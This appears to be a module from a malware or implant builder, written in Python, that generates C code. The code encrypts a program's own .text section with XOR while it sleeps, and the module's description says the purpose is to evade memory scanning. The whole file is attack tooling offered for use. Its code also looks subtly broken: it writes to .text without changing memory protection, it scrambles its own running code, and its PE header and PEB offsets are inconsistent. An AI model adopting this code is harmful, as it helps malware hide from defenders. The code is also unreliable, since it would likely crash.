class _sleep_encrypt:
    def __init__(self):
        self.name = "sleep-encrypt"
        self.desc = "Sleep Encrypt XORs memory during sleep to evade scanning"

    def gen_header(self):
        return "void _sleep_encrypted(unsigned long ms);"

    def gen_helpers(self):
        return """
static unsigned long _get_image_base(void) {
    #if defined(_WIN64)
    void* peb = (void*)__readgsqword(0x60);
    #else
    void* peb = (void*)__readfsdword(0x30);
    #endif

    if (!peb) return 0;
    return *(unsigned long*)((unsigned char*)peb + 0x10);
}

static unsigned char* _find_text_section(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        char sec_name[9];
        for (int j = 0; j < 8; j++) sec_name[j] = current_sec[j];
        sec_name[8] = 0;

        if (sec_name[0] == '.' && sec_name[1] == 't' && sec_name[2] == 'e' && sec_name[3] == 'x' && sec_name[4] == 't') {
            unsigned long va = *(unsigned int*)(current_sec + 12);
            unsigned long size = *(unsigned int*)(current_sec + 8);
            return (unsigned char*)(base + va);
        }
    }

    return 0;
}

static unsigned long _get_text_size(unsigned long base) {
    unsigned char* dos_hdr = (unsigned char*)base;
    unsigned int e_lfanew = *(unsigned int*)(dos_hdr + 0x3C);
    if (e_lfanew > 1024) return 0;

    unsigned char* nt_hdr = dos_hdr + e_lfanew;
    unsigned short num_sections = *(unsigned short*)(nt_hdr + 6);

    unsigned char* sec_hdr = nt_hdr + 24 + 96;

    for (unsigned short i = 0; i < num_sections; i++) {
        unsigned char* current_sec = sec_hdr + (i * 40);
        if (current_sec[0] == '.' && current_sec[1] == 't' && current_sec[2] == 'e' && current_sec[3] == 'x' && current_sec[4] == 't') {
            return *(unsigned int*)(current_sec + 8);
        }
    }

    return 0;
}

static void _xor_buffer(unsigned char* buffer, unsigned long size, unsigned long key) {
    for (unsigned long i = 0; i < size; i++) {
        buffer[i] ^= (unsigned char)((key >> (i % 4)) & 0xFF);
    }
}

static unsigned long _random_key(void) {
    unsigned long key = 0;
    __asm__ (
        "rdtsc\\n\\t"
        "movl %%eax, %0\\n\\t"
        : "=r" (key)
    );
    return key;
}
"""

    def gen_code(self):
        return """
void _sleep_encrypted(unsigned long ms) {
    unsigned long base = _get_image_base();
    if (!base) return;

    unsigned char* text_ptr = _find_text_section(base);
    if (!text_ptr) return;

    unsigned long text_size = _get_text_size(base);
    if (!text_size) return;

    unsigned long xor_key = _random_key();

    _xor_buffer(text_ptr, text_size, xor_key);

    Sleep(ms);

    _xor_buffer(text_ptr, text_size, xor_key);
}
"""
